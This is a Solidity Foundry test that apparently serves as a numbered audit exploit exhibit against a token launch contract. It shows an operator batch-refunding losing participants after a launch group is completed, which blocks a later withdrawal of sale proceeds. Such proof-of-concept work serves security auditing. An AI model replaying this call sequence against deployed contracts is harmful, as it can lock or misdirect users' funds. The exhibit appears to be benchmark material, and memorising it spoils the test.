// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_455_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();

        address user3 = address(7);
        vm.prank(user1);
        currency.transfer(user3, 1000 * 10 ** launch.tokenDecimals());

        bytes32[] memory ids = new bytes32[](3);
        ids[0] = bytes32(uint256(1));
        ids[1] = bytes32(uint256(2));
        ids[2] = bytes32(uint256(3));
        address[] memory users = new address[](3);
        users[0] = user1;
        users[1] = user2;
        users[2] = user3;
        _setupParticipations(ids, users);

        bytes32[] memory winners = new bytes32[](1);
        winners[0] = ids[0];
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        _attacker(operator);

        uint256 dec = 10 ** launch.tokenDecimals();
        bytes memory data1 = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), 100 * dec);
        vm.prank(testWithdrawalAddress);
        (bool okBefore,) = _probe("withdraw", address(launch), data1);

        bytes32[] memory losers = new bytes32[](2);
        losers[0] = ids[1];
        losers[1] = ids[2];
        vm.prank(operator);
        launch.batchRefund(testLaunchGroupId, losers);

        bytes memory data2 = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), 900 * dec);
        vm.prank(testWithdrawalAddress);
        (bool okAfter,) = _probe("withdraw", address(launch), data2);

        assertTrue(okBefore, "before failed");
        assertFalse(okAfter, "after succeeded - no bug");
    }
}
